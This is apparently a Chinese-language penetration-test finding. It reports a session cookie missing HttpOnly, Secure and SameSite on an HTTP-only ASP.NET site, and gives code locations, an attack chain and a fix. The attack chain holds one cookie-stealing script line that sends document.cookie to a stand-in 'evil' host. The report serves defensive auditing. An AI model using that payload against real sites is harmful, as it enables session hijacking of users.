# M-45 会话 Cookie 无 `HttpOnly` / `Secure` / `SameSite`，且全站仅明文 HTTP

| 项 | 值 |
|---|---|
| **严重性** | Medium (CVSS 3.1 估算 6.5 — `AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`；本身不直接可利用，但与 C-4/C-7 组合后成为完整会话窃取链) |
| **漏洞类型** | CWE-1004 缺 `HttpOnly` / CWE-614 缺 `Secure` / CWE-1275 缺 `SameSite` / CWE-319 明文传输 |
| **前置条件** | 需配合任意同源脚本执行能力（C-4/C-7 已提供） |
| **影响** | `userToken` 可被同源 JS 读取；任一 XSS 即等于完整会话接管 |
| **位置** | `src/www.Controllers/Url.cs`（`Response.Cookies.Append`，3 处）；`appsettings.production.json:1`（`http://127.0.0.1:8088`） |
| **PCAP** | `pcap/M45-insecure-cookie.pcapng`（4.2 KB） |
| **执行日志** | `pcap/M45-insecure-cookie.log` |
| **重放脚本** | `probe_M45.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 现状

全站唯一的会话凭证是 `userToken` Cookie。所有 `Cookies.Append` 调用均未设置任何安全属性：

```csharp
Response.Cookies.Append("userToken", HRTL_DeviceID);           // Url.cs:58
Response.Cookies.Append("userToken", HRTL_DeviceID);           // Url.cs:97
Response.Cookies.Append("userToken", HRTL_DeviceID);           // Url.cs:110
```

实测响应头：

```
Set-Cookie: userToken=7b0a4aa1e0034ec586a7fc8dc3a28746; path=/
```

**只有 `path=/`，没有 `HttpOnly`、没有 `Secure`、没有 `SameSite`。**

同时监听配置：

```json
{"AllowedHosts":"*","Kestrel":{"Endpoints":{"Http":{"Url":"http://127.0.0.1:8088"}}}}
```

**只有 HTTP 端点，没有 HTTPS。** 实测 `netstat` 无 443/8443 监听。

## 2. 三个属性的缺失各自意味着什么

| 属性 | 现状 | 该属性防的是什么 |
|---|---|---|
| `HttpOnly` | ❌ 缺失 | 防止 `document.cookie` 读取 —— **缺了就等于 JS 随时可取** |
| `Secure` | ❌ 缺失 | 防止明文 HTTP 传输 —— 缺了 Cookie 在 HTTP 上裸奔 |
| `SameSite` | ❌ 缺失 | 防止跨站请求携带 —— 缺了浏览器按默认 `Lax` 处理，跨站 POST 场景不可靠 |

## 3. 为什么这条单独看是 Medium，组合后是完整链条

单独看：本机只监听回环，无 XSS sink（前端 0 处 `v-html`），因此**当前无法直接利用**。

但把本报告中已有的条目串起来：

```
① C-4  未授权文件上传（任意扩展名白名单内）
   C-7  未授权任意文件写入（路径穿越）
        ↓
② 攻击者向 wwwroot/Customers_File 写入 payload.html
   （与 SPA 同源同域，浏览器按 text/html 渲染）
        ↓
③ 诱导已登录用户访问该 URL
        ↓
④ <script>fetch('//evil/?t='+document.cookie)</script>
        ↓
⑤ 因为 Cookie 无 HttpOnly，document.cookie 直接返回 userToken
        ↓
⑥ 攻击者持有 userToken，配合任意 UA 即可完全冒充该用户
   （HR_A_Cache 按 Cookie + UA 索引，攻击者用自己抓到的 UA 精确复现）
```

**第 ⑤ 步是整个链条的关键环节，而它只在 ⑤ 处依赖 `HttpOnly`。** 如果设置了 `HttpOnly`，即便攻击者能托管同源 HTML，也读不到 Cookie，链条在此断开。

所以这条的正确表述是：**它不是独立的漏洞，而是把 C-4/C-7 从"能上传"升级为"能接管会话"的那一环。**

## 4. 关于 `Secure` 的当前实际风险

当前部署是 `http://127.0.0.1:8088`，只监听回环——**在网络路径上不暴露**，所以 `Secure` 缺失暂时不产生实际风险。

但需要注意：

- `AllowedHosts: "*"` 表示接受任意 Host 头；
- `appsettings.json` 里还有 `"Url": "http://127.0.0.1:5000"`，说明存在多套配置；
- 若运维按常规做法改为监听 `0.0.0.0` 或前置 Nginx 做 HTTP 反代（很常见），Cookie 就会在明文 HTTP 上传输。

**这一条应作为"部署前必须修复"项，而非"当前可利用"项。**

## 5. 修复

```csharp
Response.Cookies.Append("userToken", HRTL_DeviceID, new CookieOptions
{
    HttpOnly = true,
    Secure   = true,           // 前提：全站启用 HTTPS
    SameSite = SameSiteMode.Lax,
    Path     = "/",
    MaxAge   = TimeSpan.FromDays(3)
});
```

配套：

1. **Kestrel 启用 HTTPS**（或明确要求前置反代终止 TLS），并把 `http://` 端点移除或仅绑定回环；
2. `AllowedHosts` 从 `*` 改为实际域名白名单（当前任意 Host 头都被接受，见附录 F-4 的 Host 相关分析）；
3. 三个 `Cookies.Append` 位置都要改——`Url.cs:58` / `:97` / `:110`。

## 6. 与其他条目的关系

| 条目 | 关系 |
|---|---|
| C-4 | 未授权上传 + 同源托管 → 提供脚本执行能力 |
| C-7 | 未授权任意文件写 → 同上，且可写 `.html` |
| M-5 | 会话固定（登录不轮换 `userToken`）→ 与本条同属会话管理缺陷 |
| **M-45**（本条） | Cookie 可被 JS 读取 → 把上面两条升级为会话接管 |
| M-47 | 无 CSRF 防护 → Cookie 会被跨站请求自动携带 |

会话管理的三个缺陷（不可轮换、不可 HttpOnly、不可 SameSite）都是同一个缺失：**没有把 Cookie 当作安全边界来对待**。

## 7. 诚实标注

- 本条**未做端到端利用验证**：未实际构造"上传 HTML → 诱导访问 → 窃取 Cookie"的完整链路，因为那需要浏览器环境与用户交互；
- 已实测的部分：Cookie 响应头确实无三个属性（PCAP 中可见）、确实只有 HTTP 端点、`document.cookie` 可读是 `HttpOnly` 缺失的必然结论；
- 定级 Medium 而非 High，是因为**它本身不构成独立攻击**，必须依附于 C-4/C-7。
